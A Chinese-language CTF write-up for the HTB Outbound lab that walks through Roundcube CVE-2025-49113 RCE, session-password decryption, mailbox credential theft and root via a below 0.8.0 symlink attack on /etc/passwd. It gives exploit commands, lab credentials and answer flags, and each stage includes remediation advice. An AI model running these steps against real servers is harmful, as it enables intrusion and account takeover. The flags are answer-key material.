# HTB Outbound — 完整题解

<!-- TTP-WRITEUP:COMMON:BEGIN -->
## 环境与入口

Outbound 是一台 Linux 靶机。原题对玩家开放 HTTP/80 与 SSH/22，Web 服务为 Roundcube Webmail。开始时平台提供一组 Webmail 凭据：

```text
tyler / LhKL1o9Nm3X2
```

这组凭据只用于登录 Webmail，不能直接用于 SSH。先扫描目标：

```bash
nmap -sC -sV -p22,80 TARGET_IP
```

将目标地址映射到本 Lab 使用的主机名：

```text
TARGET_IP mail.outbound.test
```

访问 `http://mail.outbound.test/`，确认 Roundcube 版本为 **1.6.10**。该版本处于 CVE-2025-49113 的受影响范围（1.6.x 中低于 1.6.11 的版本）。Roundcube 通过 Nginx/PHP-FPM 提供 Webmail，MariaDB 保存用户与 Session 数据。

## 重建边界与服务布局

本 Lab 使用 Ubuntu 24.04 的单一 Docker 目标容器，运行真实的 Roundcube、MariaDB、OpenSSH、Dovecot、Postfix 与 below：

| 服务 | 监听位置 | 玩家可见性 |
|---|---|---|
| Nginx / Roundcube | TCP/80 | 对外开放 |
| OpenSSH | TCP/22 | 对外开放 |
| Dovecot IMAP | 127.0.0.1:143 | 仅容器内部 |
| Postfix SMTP submission | 127.0.0.1:587 | 仅容器内部 |
| MariaDB | 127.0.0.1:3306 | 仅容器内部 |
| below 0.8.0 | 本地程序 | Jacob 通过 sudo 执行 |

公开复盘确认 Roundcube 使用本机 IMAP/143 与 SMTP/587，但没有确认原机具体使用的 MTA / IMAP 守护进程。因此本重建使用真实 Postfix 与 Dovecot 作为兼容实现，不声称它们就是原机的邮件守护进程。其余关键漏洞组件使用真实受影响版本，不以模拟程序替代。

## 攻击链与 Flag 设计

```text
Tyler Webmail
  └─ CVE-2025-49113
       └─ www-data RCE
            ├─ Web Flag：Jacob 的 Roundcube identity.signature（TTP 扩展）
            └─ MariaDB Roundcube Session
                 └─ decrypt.sh 解密 Jacob 邮箱密码
                      └─ Jacob Roundcube Mailbox
                           ├─ Mail Flag：迁移审计邮件（TTP 扩展）
                           └─ SSH 密码：凭据轮换邮件
                                └─ SSH as jacob
                                     ├─ User Flag
                                     └─ sudo below 0.8.0
                                          └─ CVE-2025-27591
                                               └─ Root Flag
```

Outbound 保留原题 User / Root 两个完成边界，并额外增加 Web / Mail 两个 TryToPwn 教学检查点。Web Flag 位于真实 Roundcube 身份签名，Mail Flag 位于真实邮件正文；它们是本平台的扩展，不是原始 HTB Flag。User 与 Root Flag 分别保留在真实用户文件与 root-only 文件中。

## 资料与版本依据

- [HTB Outbound](https://www.hackthebox.com/machines/outbound)
- [0xdf — HTB: Outbound](https://0xdf.gitlab.io/2025/11/15/htb-outbound.html)
- [Roundcube 1.6.10 官方 Release](https://github.com/roundcube/roundcubemail/releases/tag/1.6.10)
- [CVE-2025-49113 — NVD](https://nvd.nist.gov/vuln/detail/CVE-2025-49113)
- [below v0.8.0 上游源码](https://github.com/facebookincubator/below/tree/v0.8.0)
- [CVE-2025-27591 — NVD](https://nvd.nist.gov/vuln/detail/CVE-2025-27591)
- [固定版本的 Roundcube CVE PoC](https://github.com/hakaioffsec/CVE-2025-49113-exploit/tree/ab06610d71c422baf52610387a61f5d48ab36ccb)

CVE-2025-49113 是认证后的 PHP 对象反序列化远程代码执行问题；漏洞路径涉及设置图片上传流程中未验证的 `_from` 参数。CVE-2025-27591 则影响 below 0.9.0 之前的版本，根因是日志目录权限不安全，允许本地低权限用户通过符号链接攻击影响敏感文件权限。

## 验收记录

GitHub Actions [Outbound Lab Acceptance #41](https://github.com/10010100111000/AttackBoxModule/actions/runs/47417084981) 已将完整玩家侧攻击链纳入必需 CI。日志明确记录 Roundcube CVE RCE、Jacob Session 密码恢复、Jacob 邮箱与 Mail Flag、OpenSSH User 阶段、below Root 阶段及四阶段全链均为 PASS。

CI 的工程检查会使用容器管理接口确认初始化位置与权限；这类检查只验证构建状态，不作为玩家取旗证据。完整攻击链测试则从外部 HTTP PoC 开始，经 RCE、真实 Session 解密、浏览器登录邮箱和真实 SSH 会话取得四枚 Flag，不通过 docker exec 读取 Flag 文件。
<!-- TTP-WRITEUP:COMMON:END -->

<!-- TTP-WRITEUP:STAGE:BEGIN web-rce -->
## 第一阶段：Roundcube CVE-2025-49113 与 Web Flag

### 1. 确认真实受影响版本

登录页面源代码包含 Roundcube 的 `rcversion`。本 Lab 使用 Roundcube 1.6.10，对应数值版本 `10610`。该版本低于修复版本 1.6.11，因此符合 CVE-2025-49113 的受影响范围。

CVE-2025-49113 是一个认证后 RCE。漏洞位于设置图片上传流程：应用没有正确验证 `_from` 参数，攻击者可以借助上传文件名构造 PHP 序列化对象，并让对象数据进入 Session；随后在处理用户设置时触发反序列化，最终执行对象析构逻辑中的命令。

### 2. 使用真实 PoC 验证 RCE

在攻击机下载固定提交版本的公开 PoC：

```bash
curl -fsSLo CVE-2025-49113.php \
  https://raw.githubusercontent.com/hakaioffsec/CVE-2025-49113-exploit/ab06610d71c422baf52610387a61f5d48ab36ccb/CVE-2025-49113.php
php -l CVE-2025-49113.php
```

使用题目提供的 Tyler Webmail 凭据运行：

```bash
php CVE-2025-49113.php \
  http://mail.outbound.test \
  tyler 'LhKL1o9Nm3X2' \
  'id'
```

PoC 的成功提示只代表恶意对象已上传，不一定会把命令输出直接显示在终端。原题复盘使用 `sleep 5` 对比请求耗时，确认命令确实执行；也可以使用自己控制的监听端口接收反向 Shell。成功后命令执行身份为 `www-data`，而不是 root。

本 Lab 的独立玩家侧验收通过外部回调接收命令输出，并检查回调中的 UID 为 33（www-data）。该验证不是只检查 PoC 返回码，也不是通过 docker exec 进入容器执行命令。

### 3. 取得 Web Flag

Roundcube 的数据库连接信息保存在：

```text
/var/www/roundcube/config/config.inc.php
```

其中数据库 DSN 指向本机 MariaDB 的 `roundcube` 数据库。利用 RCE 后，可以以 Web 服务进程身份读取真实应用数据。Jacob 的默认身份记录位于 `identities` 表：

```sql
SELECT i.signature
FROM identities AS i
JOIN users AS u ON u.user_id = i.user_id
WHERE u.username = 'jacob'
  AND i.standard = 1
  AND i.del = 0
LIMIT 1;
```

本 Lab 将第一枚教学 Flag 放在 Jacob 的真实 Roundcube 身份签名字段中。它不依赖额外的隐藏 API 或模拟页面，而是通过已利用的 RCE 读取真实应用数据库中的业务数据。

```text
Web Flag: TTP{4uckdd2bwoek2h67}
```

> **Flag 来源说明：** 这是 TryToPwn 增加的 Web 教学 Flag，不属于原始 HTB Outbound 的 User / Root 两枚 Flag。

### 根因与修复

- 将 Roundcube 升级到已修复版本（1.6.11 或更高的受支持版本）。
- 不允许上传文件名、路由参数或用户可控 Session 内容进入不安全的反序列化路径。
- 对 Session 数据做完整性保护，并避免将用户输入直接传入 PHP 对象反序列化。
- Web 服务账户应遵循最小权限原则；即使 Web 层被攻破，也不应能读取不必要的数据库内容或系统秘密。
<!-- TTP-WRITEUP:STAGE:END web-rce -->

<!-- TTP-WRITEUP:STAGE:BEGIN jacob-mailbox -->
## 第二阶段：解密 Jacob Session 并访问邮箱

### 1. 找到 Jacob 的真实 Roundcube Session

Roundcube 为维持 IMAP 连接，会在 Session 中保存当前登录用户的状态及加密后的邮箱密码。数据库的 `session.vars` 字段保存 Base64 编码的 PHP 序列化数据。

利用已经取得的 www-data RCE，读取 Roundcube Session 表：

```sql
SELECT vars FROM session;
```

将候选记录 Base64 解码后，查找包含 Jacob 用户名的记录。序列化内容中可以看到类似字段：

```text
username|s:5:"jacob"
password|s:32:"<encrypted-value>"
```

其中 `password` 不是密码哈希，而是 Roundcube 保存的加密 IMAP 密码。不要把它当作可以直接用于 IMAP 或 SSH 登录的明文。

### 2. 使用 Roundcube 原生脚本解密

检查 Roundcube 配置文件中的 `des_key`。本 Lab 使用的配置与原题复盘中的密钥格式一致；Roundcube 自带的 `bin/decrypt.sh` 会读取配置并执行对应解密。

```bash
cd /var/www/roundcube
./bin/decrypt.sh '<Jacob Session 中的 password 值>'
```

解密得到 Jacob 的 Webmail 密码：

```text
595mO8DmwGeD
```

该密码用于登录 Jacob 的 Roundcube 邮箱。它不是 Jacob 的 SSH 密码；原题设计要求玩家继续阅读邮箱中的邮件，跨越下一道凭据边界。

### 3. 登录 Jacob 邮箱并阅读邮件

使用浏览器访问：

```text
http://mail.outbound.test/
```

以 Jacob 身份登录：

```text
Username: jacob
Password: 595mO8DmwGeD
```

检查 INBOX 中的邮件：

- **Mailbox migration audit receipt**：迁移审计回执正文包含本阶段 Mail Flag。
- **SSH credential rotation**：Mel 通知 Jacob 主机账户密码已轮换，并给出新的 SSH 凭据。
- **Log access approved**：说明 Jacob 已获准检查服务日志，为后续调查 below 日志目录提供线索。

迁移审计邮件中的 Flag：

```text
Mail Flag: TTP{ukazt5koihnwrw3v}
```

SSH 凭据轮换邮件中的密码为：

```text
gY4Wr3a1evp4
```

> **凭据边界：** Tyler 的初始密码只用于初始 Webmail；解密得到的 Jacob 邮箱密码只用于 Jacob Webmail；Jacob 的 SSH 密码来自邮箱中的另一封邮件。三个凭据不可混为一谈。

> **Flag 来源说明：** Mail Flag 是 TryToPwn 的教学扩展，存放在真实邮件正文中，不属于原始 HTB 的 User / Root Flag。

### 根因与修复

- Session 中保存的邮箱密码必须使用强密钥保护；密钥不能与 Web 应用配置一起暴露给低权限进程。
- 不应让 Web 服务进程能够读取可解密其他用户凭据的 Session 数据。
- Webmail 凭据与操作系统登录凭据应相互独立，不应通过邮件传递长期有效的主机密码。
- 邮件中的凭据应使用短期、可撤销的秘密分发机制，并在首次使用后轮换。
<!-- TTP-WRITEUP:STAGE:END jacob-mailbox -->

<!-- TTP-WRITEUP:STAGE:BEGIN ssh-user -->
## 第三阶段：使用邮件中的 SSH 凭据取得 User Flag

### 1. 区分 Webmail 密码与 SSH 密码

第二阶段从 Jacob 的 Session 解密得到的 `595mO8DmwGeD` 只用于登录邮箱。尝试把它用于 SSH 不会成功。

真正的主机凭据位于 Jacob 收件箱中的 **SSH credential rotation** 邮件。该邮件明确指出 Jacob 的系统账户密码已经更改，并提供新的登录密码：

```text
gY4Wr3a1evp4
```

### 2. 登录真实 OpenSSH 服务

使用邮件中的凭据登录：

```bash
ssh jacob@TARGET_IP
```

输入密码 `gY4Wr3a1evp4`。登录成功后确认当前身份：

```bash
id
whoami
```

当前用户应为 `jacob`。这一步必须通过目标实际运行的 OpenSSH 完成，不能用容器管理接口切换到 jacob 来替代。

### 3. 读取 User Flag

Jacob 的 User Flag 位于其主目录：

```bash
cat /home/jacob/user.txt
```

```text
User Flag: TTP{ie36nxbueaxhz7he}
```

该文件由 root 拥有、属组为 jacob，权限为 0640。Jacob 能读取它，但不能读取 `/root/root.txt`。玩家侧验收也会检查 Jacob 读取 Root Flag 的操作失败，以确认 User 与 Root 的权限边界没有被初始化配置意外打破。

### 根因与修复

这一步不是 SSH 协议漏洞，而是邮箱中暴露了有效的 Linux 登录凭据。邮箱访问权限因此直接影响主机访问权限。应避免通过普通邮件发送长期有效的 SSH 密码，使用短期密钥或受控秘密管理系统，并确保 Webmail 密码与系统账户密码相互独立。
<!-- TTP-WRITEUP:STAGE:END ssh-user -->

<!-- TTP-WRITEUP:STAGE:BEGIN below-root -->
## 第四阶段：利用 below CVE-2025-27591 取得 Root Flag

### 1. 检查 Jacob 的 sudo 权限

以 Jacob 的 SSH 会话执行：

```bash
sudo -l
```

本 Lab 的 sudoers 规则允许 Jacob 无密码运行真实的 below 程序，同时禁止若干配置和调试参数：

```text
(ALL : ALL) NOPASSWD: /usr/bin/below *, !/usr/bin/below --config*, !/usr/bin/below --debug*, !/usr/bin/below -d*
```

below 是用于查看和记录系统历史状态的工具。本 Lab 固定使用上游 **0.8.0**，而 CVE-2025-27591 在 0.9.0 修复。

### 2. 触发不安全的日志权限

先以 sudo 启动 below：

```bash
sudo /usr/bin/below
```

程序启动时会准备日志目录和日志文件。受影响版本会将：

- `/var/log/below` 目录设置为 0777；
- root 运行时的 `/var/log/below/error_root.log` 设置为 0666。

即使日志文件本身属于 root，父目录允许所有用户写入，Jacob 因此可以删除该目录项并创建同名符号链接。

检查权限：

```bash
stat -c '%a %n' /var/log/below
stat -c '%a %n' /var/log/below/error_root.log
```

### 3. 用符号链接影响 /etc/passwd

删除 root 日志文件，并将其替换为指向系统账户文件的符号链接：

```bash
rm -f /var/log/below/error_root.log
ln -s /etc/passwd /var/log/below/error_root.log
```

再次以 sudo 启动 below：

```bash
sudo /usr/bin/below
```

below 以 root 身份打开日志路径，并对打开的文件执行权限修改。由于路径已经是符号链接，操作会跟随链接作用到 `/etc/passwd`。检查目标文件权限：

```bash
stat -c '%a %n' /etc/passwd
```

此时 `/etc/passwd` 被改为可写，Jacob 可以追加一条 UID 0 的账户记录。原题复盘使用空密码的 UID 0 账户；为了让 CI 非交互验证更确定，本 Lab 的自动化玩家侧测试使用带已知密码哈希的 UID 0 测试账户。两种方式利用的是同一个文件权限边界。

CI 中使用的确定性验证命令如下：

```bash
echo 'bilal:$1$9thadEOP$46yLKP/db/DuNgdNSzSzU0:0:0:root:/root:/bin/bash' >> /etc/passwd
echo bilal | su - bilal -c 'cat /root/root.txt'
```

该测试账户的 UID 为 0，因此切换成功后拥有 root 权限。此处的测试账户只在一次性 CI 容器中创建；Root 阶段会修改 `/etc/passwd`，所以验收必须使用可销毁的临时目标实例。

### 4. 取得 Root Flag

成功切换到 UID 0 的账户后，读取：

```bash
id
cat /root/root.txt
```

```text
Root Flag: TTP{r6336uwggg6ciwgr}
```

玩家侧验收通过 Jacob 的真实 SSH 登录、sudo below、日志符号链接、/etc/passwd 权限变化和 UID 0 身份切换取得 Root Flag。它没有使用 docker exec、宿主机挂载或容器逃逸。

### 根因与修复

- below 0.8.0 在创建日志目录时设置了不安全的世界可写权限。
- root 日志文件也被设置为世界可写；日志路径在打开时跟随符号链接。
- Jacob 能写入日志目录，因此可以把 root 日志路径替换为指向其他敏感文件的符号链接。
- 修复方式是升级 below 至 0.9.0 或更高的修复版本，并确保日志目录和日志文件由 root 独占写入；创建日志文件时应避免跟随不可信符号链接。
- sudoers 应限制低权限用户可执行的命令和参数，但不能把参数黑名单误认为能够修复程序自身的文件权限漏洞。
<!-- TTP-WRITEUP:STAGE:END below-root -->

## 全链回顾

Outbound 的关键在于连续跨越不同的身份与权限边界：先用 Tyler 的 Webmail 身份利用真实 Roundcube 漏洞取得 www-data，再从 MariaDB-backed Session 解密 Jacob 的邮箱凭据；接着通过真实邮件取得另一组 SSH 凭据，进入 Jacob 的 Linux 账户；最后利用 sudo 授权的 below 0.8.0 日志权限问题取得 UID 0。

四枚 Flag 的顺序是 Web、Mail、User、Root。前两枚是 TryToPwn 教学扩展，后两枚对应原始 HTB 的 User / Root 完成边界。完整玩家侧链已由 Outbound CI #41 实际执行通过。
